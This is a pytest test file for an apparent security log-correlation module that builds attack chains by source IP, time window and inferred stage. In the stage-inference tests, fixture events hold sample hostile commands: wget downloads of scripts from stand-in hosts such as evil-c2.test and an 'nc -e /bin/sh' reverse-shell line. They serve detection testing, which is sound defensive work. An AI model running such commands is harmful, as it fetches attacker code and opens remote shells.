"""
Tests for src/correlation/attack_chain_builder.py

Covers: grouping by IP, session windowing, stage inference.
"""

from datetime import datetime, timedelta

import pytest

from src.correlation.attack_chain_builder import build_attack_chains
from src.parsing.log_parser import NormalizedEvent

BASE_TIME = datetime(2024, 3, 15, 14, 0, 0)
IP_A = "192.168.10.55"
IP_B = "10.0.3.77"


def _event(source_ip: str, etype: str, cmd: str = "", offset_minutes: int = 0) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=f"{source_ip}-{etype}-{offset_minutes}",
        timestamp=BASE_TIME + timedelta(minutes=offset_minutes),
        source_ip=source_ip,
        username="root",
        event_type=etype,
        command=cmd or None,
        status="success" if etype != "brute_force_attempt" else "failure",
        severity_hint="low",
        raw_message=f"{etype} {cmd}",
        metadata={},
    )


class TestEventGrouping:
    def test_events_from_same_ip_grouped_into_one_chain(self):
        events = [
            _event(IP_A, "brute_force_attempt", offset_minutes=0),
            _event(IP_A, "brute_force_attempt", offset_minutes=1),
            _event(IP_A, "ssh_login_success", offset_minutes=5),
        ]
        chains = build_attack_chains(events, {IP_A: []}, window_minutes=30)
        assert any(c.source_ip == IP_A for c in chains)
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert len(chain.events) == 3

    def test_different_ips_produce_different_chains(self):
        events = [
            _event(IP_A, "brute_force_attempt"),
            _event(IP_B, "brute_force_attempt"),
        ]
        chains = build_attack_chains(events, {}, window_minutes=30)
        ips = {c.source_ip for c in chains}
        assert IP_A in ips
        assert IP_B in ips

    def test_empty_events_returns_empty_chains(self):
        chains = build_attack_chains([], {}, window_minutes=30)
        assert chains == []


class TestSessionWindowing:
    def test_30_min_gap_creates_two_chains(self):
        events = [
            _event(IP_A, "brute_force_attempt", offset_minutes=0),
            _event(IP_A, "brute_force_attempt", offset_minutes=1),
            # Gap of 45 minutes — should start a new session
            _event(IP_A, "ssh_login_success", offset_minutes=46),
            _event(IP_A, "command_exec", offset_minutes=47),
        ]
        chains = build_attack_chains(events, {IP_A: []}, window_minutes=30)
        ip_chains = [c for c in chains if c.source_ip == IP_A]
        assert len(ip_chains) == 2

    def test_events_within_window_stay_in_one_chain(self):
        events = [_event(IP_A, "brute_force_attempt", offset_minutes=i) for i in range(10)]
        chains = build_attack_chains(events, {IP_A: []}, window_minutes=30)
        ip_chains = [c for c in chains if c.source_ip == IP_A]
        assert len(ip_chains) == 1
        assert len(ip_chains[0].events) == 10


class TestStageInference:
    def test_brute_force_maps_to_credential_access(self):
        events = [_event(IP_A, "brute_force_attempt")]
        chains = build_attack_chains(events, {IP_A: []})
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert "Credential Access" in chain.stages

    def test_successful_login_maps_to_initial_access(self):
        events = [_event(IP_A, "ssh_login_success")]
        chains = build_attack_chains(events, {IP_A: []})
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert "Initial Access" in chain.stages

    def test_payload_download_maps_correctly(self):
        events = [_event(IP_A, "payload_download", "wget http://evil.test/x.sh")]
        chains = build_attack_chains(events, {IP_A: []})
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert "Payload Download" in chain.stages

    def test_full_chain_gets_possible_compromise_stage(self):
        events = [
            _event(IP_A, "brute_force_attempt", offset_minutes=0),
            _event(IP_A, "ssh_login_success", offset_minutes=5),
            _event(IP_A, "payload_download", "wget http://evil-c2.test/payload.sh", offset_minutes=6),
            _event(IP_A, "c2_connection", "nc -e /bin/sh evil-c2.test 4444", offset_minutes=7),
        ]
        chains = build_attack_chains(events, {IP_A: ["RULE_POSSIBLE_COMPROMISE"]})
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert "Possible Compromise" in chain.stages

    def test_stage_timeline_is_ordered_by_time(self):
        events = [
            _event(IP_A, "brute_force_attempt", offset_minutes=0),
            _event(IP_A, "ssh_login_success", offset_minutes=5),
            _event(IP_A, "command_exec", offset_minutes=6),
        ]
        chains = build_attack_chains(events, {IP_A: []})
        chain = next(c for c in chains if c.source_ip == IP_A)
        timestamps = [st.timestamp for st in chain.stage_timeline]
        assert timestamps == sorted(timestamps)

    def test_chain_duration_is_correct(self):
        events = [
            _event(IP_A, "brute_force_attempt", offset_minutes=0),
            _event(IP_A, "ssh_login_success", offset_minutes=26),
        ]
        chains = build_attack_chains(events, {IP_A: []})
        chain = next(c for c in chains if c.source_ip == IP_A)
        assert abs(chain.duration_minutes - 26.0) < 1.0
